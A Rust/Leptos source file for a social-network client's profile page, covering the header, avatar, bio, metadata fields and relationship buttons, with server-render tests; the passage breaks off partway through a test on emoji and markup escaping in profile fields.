//! A profile: who the account is, what can be done about it, and what they posted.
//!
//! The two paints disagreed about this screen in three ways, and this component settles each
//! one: the header's fields (the server said `followers · following`, the client
//! `following · followers`), the bio (the server drew sanitised HTML, the client the text of
//! it), and the verbs (the server drew none). The first two are one tree now; the third is a
//! callback that is absent on the server, so the button keeps its box and loses only its
//! press.
//!
//! What stays with the screen is what this crate may not know: the tab strip, the cards
//! (a client card has verbs, a media viewer and a clock), the pagination control, and the
//! transport behind each verb. They arrive as slots, and the page owns their order — header,
//! tabs, the status list, then whatever the screen adds under it.

use crate::pages::settings::form::{ProfileField, is_link, is_local_account};
use crate::pages::settings::migration::MovedTarget;
use leptos::prelude::*;
use nodus_client_core::model::{Account, CustomEmoji, Relationship, Status};
use nodus_ui::session_style::PublishedStyle;

use crate::components::CardRenderer;
use crate::status_card::StatusCard;
use crate::{display_handle, display_name};

/// How a profile reads the banners an account published for other readers.
///
/// A callback rather than a value because only the browser has a transport: this crate owns
/// the gate and the page's lifecycle, the client owns the request. Absent on the server,
/// which has nothing to ask with and therefore draws no banners.
#[derive(Clone, Copy, Debug)]
pub struct ProfileBanners {
    /// Asks for one account's published style and hands back `None` when it has none.
    pub load: Callback<(String, Callback<Option<PublishedStyle>>)>,
}

/// A profile header with Follow, Mute and Block, then the account's posts.
///
/// `show_statuses` hides the list without forgetting that it is empty: an account with no
/// posts and a screen showing another tab are different states, and only the screen knows
/// which one it is in.
#[component]
#[expect(
    clippy::too_many_lines,
    reason = "one profile page: the header, the tabs and the status list are one tree"
)]
pub fn ProfilePage(
    /// The account this page is about.
    #[prop(into)]
    account: Signal<Account>,
    /// How the reader stands with the account, or `None` while nobody has answered: a verb
    /// without an answer would have to guess "follow" or "unfollow".
    #[prop(into)]
    relationship: Signal<Option<Relationship>>,
    /// The posts, as a signal so the client can append a page without rebuilding the header.
    statuses: Signal<Vec<Status>>,
    /// Posts the account pinned to its profile, drawn above the regular list.
    #[prop(into, default = Signal::stored(Vec::new()))]
    pinned_statuses: Signal<Vec<Status>>,
    /// Whether the status list is the tab on show.
    #[prop(into)]
    show_statuses: Signal<bool>,
    /// The screen's own tab strip, drawn between the header and the list.
    #[prop(optional)]
    tabs: Option<ChildrenFn>,
    /// The screen's own foot: the next page, another tab's list, a transport error.
    #[prop(optional)]
    after: Option<ChildrenFn>,
    /// Paints one status. Absent (the server) means the shared card without verbs.
    #[prop(optional)]
    card: Option<CardRenderer>,
    /// How old a status is, in words, from the caller's clock. Only the default card reads
    /// it; a caller that paints its own cards already owns a clock.
    #[prop(optional)]
    age_of: Option<Callback<String, String>>,
    /// Follows or unfollows; the flag says which. Absent on the server.
    #[prop(optional)]
    on_follow: Option<Callback<(String, bool)>>,
    /// Mutes or unmutes; the flag says which. Absent on the server.
    #[prop(optional)]
    on_mute: Option<Callback<(String, bool)>>,
    /// Blocks or unblocks; the flag says which. Absent on the server.
    #[prop(optional)]
    on_block: Option<Callback<(String, bool)>>,
    /// Opens the picture full size. Absent on the server, where the box is inert.
    #[prop(optional)]
    on_avatar: Option<Callback<String>>,
    /// Whether the reader can act on the relationship at all.
    #[prop(into, default = Signal::stored(true))]
    show_verbs: Signal<bool>,
    /// The metadata rows this account carries, or `None` when the caller has none to show.
    ///
    /// The rows the account published on its profile, ticked where the instance verified
    /// the link. Every profile may carry them, owner or visitor; `owner` below is only the
    /// door into Settings.
    #[prop(optional)]
    fields: Option<Signal<Vec<ProfileField>>>,
    /// Whether the reader owns this profile. The owner gets one door into Settings, where
    /// the account pictures are edited; nobody edits on the page.
    #[prop(into, default = Signal::stored(false))]
    owner: Signal<bool>,
    /// How this paint reads the banners the account published for readers. Absent on the
    /// server, which has no transport and draws no banners.
    banners: Option<ProfileBanners>,
    /// True while the full profile document has not arrived yet, reserving fixed-height
    /// banner and bio placeholders to prevent layout shift.
    #[prop(into, default = Signal::stored(false))]
    loading: Signal<bool>,
) -> impl IntoView {
    let published = RwSignal::new(None::<PublishedStyle>);
    let capability = nodus_ui::capabilities::serves();
    let account_id = Memo::new(move |_| account.with(|a| a.id.clone()));
    if let Some(banners) = banners {
        // One read per account, even if the capability answer arrives in two steps: the
        // second run sees the id already asked for and leaves the answer alone.
        let requested = StoredValue::new(None::<String>);
        // Owned by the page, not by the effect run that starts the read. The capability
        // answer re-runs the effect, and a callback created inside it would be disposed
        // with that run before the read answers; `Callback::run` then panics and the
        // banners never reach `published`.
        let done = Callback::new(move |style: Option<PublishedStyle>| published.set(style));
        Effect::new(move |_| {
            let at = capability.get();
            let id = account_id.get();
            if !nodus_ui::capabilities::reads_public_banners(at.as_ref(), true) {
                requested.set_value(None);
                return;
            }
            if requested.get_value().as_deref() == Some(id.as_str()) {
                return;
            }
            requested.set_value(Some(id.clone()));
            // The previous account's banners must not stand in for this account's while
            // its own read is in flight.
            published.set(None);
            banners.load.run((id, done));
        });
    }

    // Memoize header media & bio so tab switches, relationship loads, and count updates
    // never reload images or remount TranslatableBio.
    let banner_state = Memo::new(move |_| {
        account.with(|a| {
            let header = nodus_ui::picture::banner(&a.header);
            let header_still = nodus_ui::picture::banner_still(&a.header);
            let header_shape = nodus_ui::picture::banner_box(a.header_shape());
            let header_blurhash = a.banner_blurhash.clone();
            (
                header,
                header_still,
                header_shape,
                header_blurhash,
                loading.get(),
            )
        })
    });
    let avatar_state = Memo::new(move |_| {
        account.with(|a| {
            let avatar = nodus_ui::picture::avatar(&a.avatar);
            let avatar_shape = nodus_ui::picture::avatar_box(a.avatar_shape());
            let avatar_blurhash = a.avatar_blurhash.clone();
            let avatar_decorations = a.avatar_decorations.clone();
            let is_cat = a.is_cat;
            let online_status = a.online_status.clone();
            let has_header = !nodus_ui::picture::banner(&a.header).is_empty();
            (
                avatar,
                avatar_shape,
                avatar_blurhash,
                avatar_decorations,
                is_cat,
                online_status,
                has_header,
            )
        })
    });
    let bio_state = Memo::new(move |_| {
        account.with(|a| {
            let links = nodus_ui::links::hosts();
            let has_bio =
                !nodus_ui::html::prepared_with_hosts(&a.note, &a.emojis, &links).is_empty();
            (has_bio, a.note.clone(), a.emojis.clone(), loading.get())
        })
    });

    // Stored for the same reason the card stores its slots: the children are taken out of
    // the page once, and a captured `ChildrenFn` would have to be cloned out of `Fn`.
    let tabs = StoredValue::new(tabs);
    let after = StoredValue::new(after);
    let custom = StoredValue::new(card);

    let pinned_rows = move || pinned_statuses.get();
    let pinned_ids = Memo::new(move |_| {
        pinned_statuses
            .get()
            .into_iter()
            .map(|status| status.id)
            .collect::<std::collections::HashSet<_>>()
    });
    let rows = move || {
        let skip = pinned_ids.get();
        statuses
            .get()
            .into_iter()
            .filter(|status| !skip.contains(&status.id))
            .collect::<Vec<_>>()
    };
    let render = move |status: Status| {
        custom.with_value(|custom| match custom.as_ref() {
            Some(card) => card(status, nodus_ui::media_grid::GalleryMode::Compact),
            None => default_card(status, age_of),
        })
    };

    view! {
        <crate::Screen>
            <nodus_ui::PublishedTopBanner style=Signal::derive(move || published.get()) />
            <header class="card overflow-hidden border border-base-300 bg-base-100 shadow-sm">
                {move || {
                    let (header, header_still, header_shape, header_blurhash, is_loading) =
                        banner_state.get();
                    if !header.is_empty() {
                        // With a published shape the ratio owns the height (capped to keep
                        // tall banners bounded); without one the layout keeps its fixed strip.
                        let header_class = if header_shape.is_some() {
                            "max-h-56 w-full object-cover"
                        } else {
                            "h-32 w-full object-cover"
                        };
                        view! {
                            <nodus_ui::picture::Picture
                                src=header
                                still=header_still
                                shape=header_shape
                                blurhash=header_blurhash
                                class=header_class
                                priority=true
                            />
                        }
                        .into_any()
                    } else if is_loading {
                        view! {
                            <div
                                class="h-32 w-full animate-pulse bg-base-300/60"
                                aria-hidden="true"
                                data-profile-banner-placeholder=""
                            ></div>
                        }
                        .into_any()
                    } else {
                        ().into_any()
                    }
                }}
                <div class="card-body gap-3 p-4">
                    <div class="flex items-start gap-3">
                        {move || {
                            let (
                                avatar,
                                avatar_shape,
                                avatar_blurhash,
                                avatar_decorations,
                                is_cat,
                                online_status,
                                has_header,
                            ) = avatar_state.get();
                            let has_avatar = !avatar.is_empty();
                            let picture = StoredValue::new(avatar.clone());
                            face(
                                has_avatar,
                                avatar,
                                avatar_shape,
                                avatar_blurhash,
                                avatar_decorations,
                                is_cat,
                                online_status,
                                picture,
                                on_avatar,
                                !has_header,
                            )
                        }}
                        <div class="min-w-0 flex-1">
                            <h1 class="truncate text-lg font-semibold">
                                {move || {
                                    let (name, emojis) = account.with(|a| {
                                        (display_name(&a.display_name, &a.acct), a.emojis.clone())
                                    });
                                    view! { <crate::EmojiText text=name emojis=emojis/> }
                                }}
                            </h1>
                            {move || {
                                let (local_account, badge_roles) = account.with(|a| {
                                    let roles: Vec<nodus_client_core::model::AccountRole> = a
                                        .roles
                                        .iter()
                                        .filter(|role| role.badge)
                                        .cloned()
                                        .collect();
                                    (is_local_account(&a.acct), roles)
                                });
                                let has_badges = badge_roles
                                    .iter()
                                    .any(|role| !role.name.trim().is_empty());
                                has_badges.then(|| {
                                    view! {
                                        <div
                                            class="mt-1 flex flex-wrap items-center gap-1"
                                            role="group"
                                            aria-label=if local_account { "Profile tags" } else { "Profile badges" }
                                            data-profile-badges=""
                                            data-local-account=local_account.to_string()
                                        >
                                            {nodus_ui::components::account_roles::RoleChips(
                                                nodus_ui::components::account_roles::RoleChipsProps {
                                                    roles: badge_roles,
                                                    badges_only: true,
                                                    limit: usize::MAX,
                                                    chip_class: "badge badge-outline badge-sm gap-1",
                                                },
                                            )}
                                        </div>
                                    }
                                })
                            }}
                            <p class="flex flex-wrap items-center gap-2 truncate text-sm opacity-60">
                                <span>{move || account.with(|a| display_handle(&a.acct))}</span>
                                {move || {
                                    let status = account.with(|a| a.online_status.clone());
                                    view! { <nodus_ui::picture::OnlineBadge status=status/> }
                                }}
                            </p>
                            {move || {
                                account
                                    .with(|a| a.moved_to.as_ref().map(MovedTarget::of))
                                    .map(|target| {
                                        let MovedTarget { label, href } = target;
                                        view! {
                                            <div
                                                class="mt-2 rounded-box border border-warning/40 bg-warning/10 p-3 text-sm"
                                                data-profile-moved=""
                                            >
                                                <p>
                                                    "This account has moved to "
                                                    {match href {
                                                        Some(href) => {
                                                            view! { <a class="link" href=href>{label}</a> }
                                                                .into_any()
                                                        }
                                                        None => view! { <span>{label}</span> }.into_any(),
                                                    }}
                                                    "."
                                                </p>
                                                <p class="mt-1 text-xs opacity-70">
                                                    "Follow the new account to keep seeing its posts; this profile is a redirect."
                                                </p>
                                            </div>
                                        }
                                    })
                            }}
                            <p class="mt-2 min-h-4 text-xs opacity-60 tabular-nums">
                                {move || {
                                    account.with(|a| {
                                        format!(
                                            "{} posts · {} following · {} followers",
                                            a.statuses_count, a.following_count, a.followers_count,
                                        )
                                    })
                                }}
                            </p>
                        </div>
                    </div>
                    <Show when=move || owner.get()>{owner_door}</Show>
                    {move || {
                        let (has_bio, note, emojis, is_loading) = bio_state.get();
                        if has_bio {
                            view! {
                                <nodus_ui::components::status::body::translate::TranslatableBio
                                    raw=note
                                    emojis=emojis
                                />
                            }
                            .into_any()
                        } else if is_loading {
                            view! {
                                <div
                                    class="flex min-h-10 flex-col gap-2"
                                    aria-hidden="true"
                                    data-profile-bio-placeholder=""
                                >
                                    <div class="h-3.5 w-3/4 animate-pulse rounded bg-base-300/70"></div>
                                    <div class="h-3.5 w-1/2 animate-pulse rounded bg-base-300/70"></div>
                                </div>
                            }
                            .into_any()
                        } else {
                            ().into_any()
                        }
                    }}
                    {facts(account)}
                    {move || {
                        let descriptive_roles: Vec<nodus_client_core::model::AccountRole> =
                            account.with(|a| {
                                a.roles
                                    .iter()
                                    .filter(|role| !role.badge)
                                    .cloned()
                                    .collect()
                            });
                        let has_descriptive_roles = descriptive_roles
                            .iter()
                            .any(|role| !role.name.trim().is_empty());
                        has_descriptive_roles.then(|| {
                            view! {
                                <div class="mt-2 flex flex-wrap items-center gap-1" data-profile-roles="">
                                    <span class="text-xs opacity-60">"Roles"</span>
                                    {nodus_ui::components::account_roles::RoleChips(
                                        nodus_ui::components::account_roles::RoleChipsProps {
                                            roles: descriptive_roles,
                                            badges_only: false,
                                            limit: usize::MAX,
                                            chip_class: "badge badge-outline badge-sm gap-1",
                                        },
                                    )}
                                </div>
                            }
                        })
                    }}
                    {fields.map(|fields| metadata(fields, account))}
                    <Show when=move || show_verbs.get()>
                        {move || {
                            let rel = relationship.get();
                            let target = StoredValue::new(account_id.get_untracked());
                            let ready = rel.is_some();
                            let ((follow, follow_on), (mute, mute_on), (block, block_on)) =
                                match rel {
                                    Some(found) => (
                                        if found.following {
                                            ("Unfollow", false)
                                        } else {
                                            ("Follow", true)
                                        },
                                        if found.muting {
                                            ("Unmute", false)
                                        } else {
                                            ("Mute", true)
                                        },
                                        if found.blocking {
                                            ("Unblock", false)
                                        } else {
                                            ("Block", true)
                                        },
                                    ),
                                    None => (("…", false), ("…", false), ("…", false)),
                                };
                            view! {
                                <div class="flex flex-wrap items-center gap-2">
                                    {verb(
                                        follow,
                                        if follow_on { "btn btn-primary btn-sm" } else { "btn btn-outline btn-sm" },
                                        follow_on,
                                        target,
                                        on_follow,
                                        ready,
                                    )}
                                    {verb(mute, "btn btn-ghost btn-sm", mute_on, target, on_mute, ready)}
                                    {verb(block, "btn btn-ghost btn-sm text-error", block_on, target, on_block, ready)}
                                </div>
                            }
                        }}
                    </Show>
                </div>
            </header>

            {tabs.with_value(|tabs| tabs.as_ref().map(|tabs| tabs()))}
            <Show when=move || show_statuses.get()>
                <Show when=move || !pinned_rows().is_empty()>
                    <section class="flex flex-col gap-2" aria-label="Pinned posts" data-profile-pinned="">
                        <h2 class="text-sm font-semibold opacity-70">"Pinned"</h2>
                        <ul class="flex flex-col gap-3">
                            <For each=pinned_rows key=|status| status.id.clone() let:status>
                                {render(status)}
                            </For>
                        </ul>
                    </section>
                </Show>
                <ul class="flex flex-col gap-3">
                    <For each=rows key=|status| status.id.clone() let:status>
                        {render(status)}
                    </For>
                </ul>
            </Show>
            {after.with_value(|after| after.as_ref().map(|after| after()))}
        </crate::Screen>
    }
}

/// The owner's one door out of the page: Settings, where the account pictures are edited.
///
/// The controls used to live here, in one row that mixed the account's own pictures with
/// the artwork published for readers. Editing a profile on the profile is how those two
/// configurations came to look like one; this link is what is left of it on the page.
///
/// One link, to the settings section that owns the account pictures. A second link straight
/// into the style editor would be a second route into customization, and `docs/04-ui.md`
/// allows the profile at most one.
fn owner_door() -> AnyView {
    view! {
        <p class="text-xs opacity-70" data-profile-owner-door="">
            "Your "
            <a class="link" href="/settings/profile">"profile pictures"</a>
            " are edited in Settings."
        </p>
    }
    .into_any()
}

/// The profile picture, in the rounded box the account row draws.
///
/// The box is drawn even with no picture, so the names beside it keep their place. Without
/// a callback the box is a `span` with the client's title and none of its affordance: the
/// server paints the same rectangle the client boots in, and a picture that is not there
/// would move the name by twelve units.
#[expect(
    clippy::too_many_arguments,
    reason = "renders the profile avatar with optional shape, blurhash, decorations, and expand handler"
)]
fn face(
    has_avatar: bool,
    avatar: String,
    shape: Option<nodus_ui::picture::PictureBox>,
    blurhash: Option<String>,
    decorations: Vec<nodus_client_core::model::AvatarDecoration>,
    is_cat: bool,
    online_status: Option<String>,
    source: StoredValue<String>,
    on_avatar: Option<Callback<String>>,
    priority: bool,
) -> AnyView {
    let still = nodus_ui::picture::avatar_still(&avatar);
    let decorations_below = decorations.clone();
    let decorations_above = decorations;
    let picture = has_avatar.then(|| {
        view! {
            <nodus_ui::picture::Picture
                src=avatar
                still=still
                width=64
                height=64
                shape=shape
                blurhash=blurhash
                class="h-16 w-16 rounded-full object-cover"
                priority=priority
            />
        }
    });
    if let Some(on_avatar) = on_avatar {
        return view! {
            <button
                class="avatar relative cursor-zoom-in overflow-visible rounded-full focus-visible:outline-2 focus-visible:outline-offset-2 focus-visible:outline-primary"
                type="button"
                title="Expand picture"
                on:click=move |_| on_avatar.run(source.get_value())
            >
                <nodus_ui::picture::CatEars is_cat=is_cat/>
                <nodus_ui::picture::AvatarDecorations decorations=decorations_below below=true/>
                <div class="relative z-0 h-16 w-16 shrink-0 overflow-hidden rounded-full bg-base-300">{picture}</div>
                <nodus_ui::picture::AvatarDecorations decorations=decorations_above below=false/>
                <nodus_ui::picture::OnlineIndicator status=online_status/>
            </button>
        }
        .into_any();
    }
    view! {
        <span class="avatar relative cursor-default overflow-visible pointer-events-none" title="Expand picture">
            <nodus_ui::picture::CatEars is_cat=is_cat/>
            <nodus_ui::picture::AvatarDecorations decorations=decorations_below below=true/>
            <div class="relative z-0 h-16 w-16 shrink-0 overflow-hidden rounded-full bg-base-300">{picture}</div>
            <nodus_ui::picture::AvatarDecorations decorations=decorations_above below=false/>
            <nodus_ui::picture::OnlineIndicator status=online_status/>
        </span>
    }
    .into_any()
}

/// Formats a birthday string, stripping placeholder years (`< 1900`) that Misskey emits
/// for yearless birthdays (e.g. `"0003-11-18"` -> `"11-18"`).
fn format_birthday(raw: &str) -> String {
    let trimmed = raw.trim();
    let bytes = trimmed.as_bytes();
    let is_iso_date = bytes.len() == 10
        && bytes[4] == b'-'
        && bytes[7] == b'-'
        && bytes[..4].iter().all(u8::is_ascii_digit)
        && bytes[5..7].iter().all(u8::is_ascii_digit)
        && bytes[8..10].iter().all(u8::is_ascii_digit);
    if is_iso_date && trimmed[..4].parse::<u16>().is_ok_and(|year| year < 1900) {
        return trimmed[5..10].to_owned();
    }
    trimmed.to_owned()
}

/// Whether a profile member has text worth showing.
fn non_empty(value: Option<&str>) -> Option<String> {
    value
        .map(str::trim)
        .filter(|text| !text.is_empty())
        .map(str::to_owned)
}

/// The profile facts the account publishes, as label/value pairs.
fn profile_facts(account: &Account) -> Vec<(&'static str, String)> {
    let mut facts = Vec::new();
    if let Some(created_at) = non_empty(account.created_at.as_deref()) {
        let joined = created_at
            .get(..10)
            .map_or_else(|| created_at.clone(), str::to_owned);
        facts.push(("Joined", joined));
    }
    if let Some(language) = non_empty(account.language.as_deref()) {
        facts.push(("Language", language));
    }
    if let Some(location) = non_empty(account.location.as_deref()) {
        facts.push(("Location", location));
    }
    if let Some(birthday) = non_empty(account.birthday.as_deref()) {
        facts.push(("Birthday", format_birthday(&birthday)));
    }
    facts
}

/// The compact facts row, absent when the account publishes none of them.
fn facts(account: Signal<Account>) -> AnyView {
    let rows = Memo::new(move |_| profile_facts(&account.get()));
    view! {
        <Show when=move || rows.with(|facts| !facts.is_empty())>
            <dl
                class="mt-2 flex flex-wrap gap-x-4 gap-y-1 text-xs opacity-70"
                data-profile-facts=""
            >
                {move || {
                    rows.get()
                        .into_iter()
                        .map(|(label, value)| {
                            view! {
                                <div class="inline-flex min-w-0 items-baseline gap-1">
                                    <dt class="shrink-0 opacity-60">{label}</dt>
                                    <dd class="min-w-0 break-all">{value}</dd>
                                </div>
                            }
                        })
                        .collect_view()
                }}
            </dl>
        </Show>
    }
    .into_any()
}

/// The metadata rows, under the bio: a label and what it points at.
///
/// The block is absent when there are no rows, and each value is a `rel="me"` link only
/// when it is one: the mark says the instance verified a link, so a tick beside a sentence
/// would be a claim about something the instance never checked.
fn metadata(fields: Signal<Vec<ProfileField>>, account: Signal<Account>) -> AnyView {
    view! {
        <Show when=move || !fields.get().is_empty()>
            <dl class="mt-2 flex flex-col gap-1 text-sm">
                {move || {
                    let emojis = account.with(|a| a.emojis.clone());
                    fields
                        .get()
                        .into_iter()
                        .map(|field| metadata_row(field, &emojis))
                        .collect_view()
                }}
            </dl>
        </Show>
    }
    .into_any()
}

/// One metadata row: the label, then the value and the instance's verdict on it.
///
/// Both halves are plain text from the account, so they go through [`crate::EmojiText`]:
/// known shortcodes expand to the account's own emoji image, unknown shortcodes stay text,
/// and markup in either half is escaped rather than becoming element structure. A linked
/// value keeps the safe anchor and puts the expanded text inside it.
fn metadata_row(field: ProfileField, emojis: &[CustomEmoji]) -> AnyView {
    let value = field.value.trim().to_owned();
    let linked = is_link(&value);
    let name = field.name;
    let value_emojis = emojis.to_vec();
    let name_emojis = emojis.to_vec();
    let shown = if linked {
        view! {
            <a
                class="link rounded-sm focus-visible:bg-primary/10 focus-visible:outline-2 focus-visible:outline-offset-1 focus-visible:outline-primary"
                rel="me"
                href=value.clone()
            >
                <crate::EmojiText text=value.clone() emojis=value_emojis/>
            </a>
        }
        .into_any()
    } else {
        view! { <crate::EmojiText text=value.clone() emojis=value_emojis/> }.into_any()
    };
    let mark = field.verified_at.is_some().then(|| {
        view! {
            <span class="badge badge-success badge-xs ml-1" role="img" aria-label="Verified link">
                "✔"
            </span>
        }
    });
    view! {
        <div class="flex gap-2">
            <dt class="shrink-0 font-semibold">
                <crate::EmojiText text=name emojis=name_emojis/>
            </dt>
            <dd class="min-w-0 break-all">{shown}{mark}</dd>
        </div>
    }
    .into_any()
}

/// One relationship verb, in the client's box.
///
/// The button is disabled rather than absent where there is no callback or no relationship:
/// the server paints the whole row the client does, and a control that is missing is a row
/// whose width changes when the client boots.
fn verb(
    label: &'static str,
    class: &'static str,
    on: bool,
    target: StoredValue<String>,
    send: Option<Callback<(String, bool)>>,
    ready: bool,
) -> AnyView {
    let disabled = !ready || send.is_none();
    view! {
        <button
            type="button"
            class=class
            disabled=disabled
            on:click=move |_| {
                if let Some(send) = send {
                    send.run((target.get_value(), on));
                }
            }
        >
            {label}
        </button>
    }
    .into_any()
}

/// The card the server paints and the client's fallback: the shared card with no verbs.
///
/// A boost's age belongs to the boosted post, which is the line the card draws.
fn default_card(status: Status, age_of: Option<Callback<String, String>>) -> AnyView {
    let created_at = status
        .reblog
        .as_ref()
        .map_or(status.created_at.as_str(), |inner| {
            inner.created_at.as_str()
        })
        .to_owned();
    let age = age_of.map_or_else(String::new, |age_of| age_of.run(created_at));
    let inner = status.reblog.as_deref().unwrap_or(&status);
    let author_path = nodus_ui::links::account_path(&inner.account.acct);
    let thread_path =
        nodus_ui::links::status_path(&inner.account.acct, &inner.id, inner.url.as_deref());
    view! {
        <StatusCard
            status=status
            age=age
            author_path=author_path
            thread_path=thread_path
            interactive=false
        />
    }
    .into_any()
}

#[cfg(test)]
mod tests {
    use leptos::prelude::{CustomAttribute as _, IntoAny, Owner, RenderHtml as _, Signal};
    use nodus_client_core::model::{Account, AccountRole, MovedAccount, Status, Visibility};

    use super::{ProfilePage, ProfilePageProps};

    fn render_profile(account: Account) -> String {
        Owner::new().with(|| {
            let statuses = Signal::derive(Vec::new);
            ProfilePage(ProfilePageProps {
                account: Signal::stored(account),
                relationship: Signal::stored(None),
                statuses,
                pinned_statuses: Signal::stored(Vec::new()),
                show_statuses: Signal::stored(true),
                tabs: None,
                after: None,
                card: None,
                age_of: None,
                on_follow: None,
                on_mute: None,
                on_block: None,
                on_avatar: None,
                show_verbs: Signal::stored(false),
                fields: None,
                owner: Signal::stored(false),
                banners: None,
                loading: Signal::stored(false),
            })
            .to_html()
        })
    }

    fn render_owned_profile() -> String {
        Owner::new().with(|| {
            let statuses = Signal::derive(Vec::new);
            ProfilePage(ProfilePageProps {
                account: Signal::stored(account_with_picture()),
                relationship: Signal::stored(None),
                statuses,
                pinned_statuses: Signal::stored(Vec::new()),
                show_statuses: Signal::stored(false),
                tabs: None,
                after: None,
                card: None,
                age_of: None,
                on_follow: None,
                on_mute: None,
                on_block: None,
                on_avatar: None,
                show_verbs: Signal::stored(false),
                fields: None,
                owner: Signal::stored(true),
                banners: None,
                loading: Signal::stored(false),
            })
            .to_html()
        })
    }

    #[test]
    fn loading_profile_reserves_banner_avatar_and_bio_placeholders() {
        let mut account = account_with_picture();
        account.header = String::new();
        account.avatar = String::new();
        account.note = String::new();
        let html = Owner::new().with(|| {
            let statuses = Signal::derive(Vec::new);
            ProfilePage(ProfilePageProps {
                account: Signal::stored(account),
                relationship: Signal::stored(None),
                statuses,
                pinned_statuses: Signal::stored(Vec::new()),
                show_statuses: Signal::stored(false),
                tabs: None,
                after: None,
                card: None,
                age_of: None,
                on_follow: None,
                on_mute: None,
                on_block: None,
                on_avatar: None,
                show_verbs: Signal::stored(false),
                fields: None,
                owner: Signal::stored(false),
                banners: None,
                loading: Signal::stored(true),
            })
            .to_html()
        });
        assert!(html.contains("data-profile-banner-placeholder"), "{html}");
        assert!(html.contains("h-32 w-full"), "{html}");
        assert!(html.contains("data-profile-bio-placeholder"), "{html}");
        assert!(html.contains("h-16 w-16 shrink-0"), "{html}");
        assert!(html.contains("tabular-nums"), "{html}");
    }

    fn account_with_picture() -> Account {
        Account {
            id: "1".to_owned(),
            acct: "alice@example.org".to_owned(),
            display_name: "Alice".to_owned(),
            note: String::new(),
            avatar: "https://social.test/media/1/avatar".to_owned(),
            avatar_meta: None,
            created_at: None,
            language: None,
            location: None,
            birthday: None,
            avatar_blurhash: None,
            banner_blurhash: None,
            header: "https://social.test/media/2/header".to_owned(),
            header_meta: None,
            bot: false,
            locked: false,
            followers_count: 0,
            following_count: 0,
            statuses_count: 0,
            last_status_at: None,
            discoverable: None,
            indexable: None,
            noindex: None,
            fields: Vec::new(),
            also_known_as: Vec::new(),
            moved_to: None,
            emojis: Vec::new(),
            roles: Vec::new(),
            avatar_decorations: Vec::new(),
            is_cat: false,
            online_status: None,
            followers_visibility: None,
            following_visibility: None,
        }
    }

    #[test]
    fn a_moved_profile_names_the_target_and_links_to_it() {
        let mut account = account_with_picture();
        account.moved_to = Some(MovedAccount {
            id: "https://example.social/users/heir".to_owned(),
            uri: "https://example.social/users/heir".to_owned(),
            url: "https://example.social/@heir".to_owned(),
            username: "heir".to_owned(),
            acct: "heir@example.social".to_owned(),
            domain: "example.social".to_owned(),
        });
        let html = render_profile(account);
        assert!(html.contains("This account has moved to"), "{html}");
        assert!(html.contains("@heir@example.social"), "{html}");
        assert!(html.contains("href=\"/@heir@example.social\""), "{html}");
        assert!(!html.contains("href=\"/accounts/"), "{html}");
        assert!(html.contains("data-profile-moved"), "{html}");
    }

    fn render_profile_note(note: &str) -> String {
        let account = Account {
            id: "1".to_owned(),
            acct: "alice@example.org".to_owned(),
            display_name: "Alice".to_owned(),
            note: note.to_owned(),
            avatar: String::new(),
            avatar_meta: None,
            created_at: None,
            language: None,
            location: None,
            birthday: None,
            avatar_blurhash: None,
            banner_blurhash: None,
            header: String::new(),
            header_meta: None,
            bot: false,
            locked: false,
            followers_count: 0,
            following_count: 0,
            statuses_count: 0,
            last_status_at: None,
            discoverable: None,
            indexable: None,
            noindex: None,
            fields: Vec::new(),
            also_known_as: Vec::new(),
            moved_to: None,
            emojis: Vec::new(),
            roles: Vec::new(),
            avatar_decorations: Vec::new(),
            is_cat: false,
            online_status: None,
            followers_visibility: None,
            following_visibility: None,
        };
        render_profile(account)
    }

    #[test]
    fn the_profile_pictures_let_the_document_choose_the_still() {
        let mut account = Account {
            id: "1".to_owned(),
            acct: "alice@example.org".to_owned(),
            display_name: "Alice".to_owned(),
            note: String::new(),
            avatar: "https://social.test/media/1/avatar".to_owned(),
            avatar_meta: None,
            created_at: None,
            language: None,
            location: None,
            birthday: None,
            avatar_blurhash: None,
            banner_blurhash: None,
            header: "https://social.test/media/2/header".to_owned(),
            header_meta: None,
            bot: false,
            locked: false,
            followers_count: 0,
            following_count: 0,
            statuses_count: 0,
            last_status_at: None,
            discoverable: None,
            indexable: None,
            noindex: None,
            fields: Vec::new(),
            also_known_as: Vec::new(),
            moved_to: None,
            emojis: Vec::new(),
            roles: Vec::new(),
            avatar_decorations: Vec::new(),
            is_cat: false,
            online_status: None,
            followers_visibility: None,
            following_visibility: None,
        };
        let html = render_profile(account.clone());
        assert_eq!(html.matches("<picture>").count(), 2, "{html}");
        assert!(
            html.contains("srcset=\"https://social.test/media/2/header_static\""),
            "{html}"
        );
        assert!(
            html.contains("srcset=\"https://social.test/media/1/avatar_static\""),
            "{html}"
        );
        assert!(html.contains("width=\"64\""), "{html}");
        // The banner comes first in the document, so it is the one the browser loads eagerly.
        let banner = html.find("header_static").expect("no banner source");
        let avatar = html.find("avatar_static").expect("no avatar source");
        assert!(banner < avatar, "the banner must lead: {html}");
        account.header = String::new();
        let html = render_profile(account);
        assert!(html.contains("loading=\"eager\""), "{html}");
    }

    fn render_profile_with_fields(
        account: Account,
        fields: Vec<crate::pages::settings::form::ProfileField>,
    ) -> String {
        Owner::new().with(|| {
            let statuses = Signal::derive(Vec::new);
            ProfilePage(ProfilePageProps {
                account: Signal::stored(account),
                relationship: Signal::stored(None),
                statuses,
                pinned_statuses: Signal::stored(Vec::new()),
                show_statuses: Signal::stored(false),
                tabs: None,
                after: None,
                card: None,
                age_of: None,
                on_follow: None,
                on_mute: None,
                on_block: None,
                on_avatar: None,
                show_verbs: Signal::stored(false),
                fields: Some(Signal::derive(move || fields.clone())),
                owner: Signal::stored(false),
                banners: None,
                loading: Signal::stored(false),
            })
            .to_html()
        })
    }

    #[test]
    fn profile_fields_draw_account_emojis_and_keep_unknown_shortcodes_as_text() {
        let mut account = account_with_picture();
        account.acct = "ayanepuna@misskey.io".to_owned();
        account.emojis = vec![
            nodus_client_core::model::CustomEmoji {
                shortcode: "pixiv".to_owned(),
                url: "https://cdn.test/pixiv.png".to_owned(),
                static_url: None,
            },
            nodus_client_core::model::CustomEmoji {
                shortcode: "booth_logo".to_owned(),
                url: "https://cdn.test/booth.png".to_owned(),
                static_url: None,
            },
        ];
        let fields = vec![
            crate::pages::settings::form::ProfileField {
                name: ":pixiv:".to_owned(),
                value: "https://pixiv.net/users/1".to_owned(),
                verified_at: None,
            },
            crate::pages::settings::form::ProfileField {
                name: ":booth_logo:".to_owned(),
                value: ":unicode_1d54f_bg_black:".to_owned(),
                verified_at: None,
            },
            crate::pages::settings::form::ProfileField {
                name: "<b>Not markup</b>".to_owned(),
                value: "plain :missing:".to_owned(),
                verified_at: None,
            },
        ];
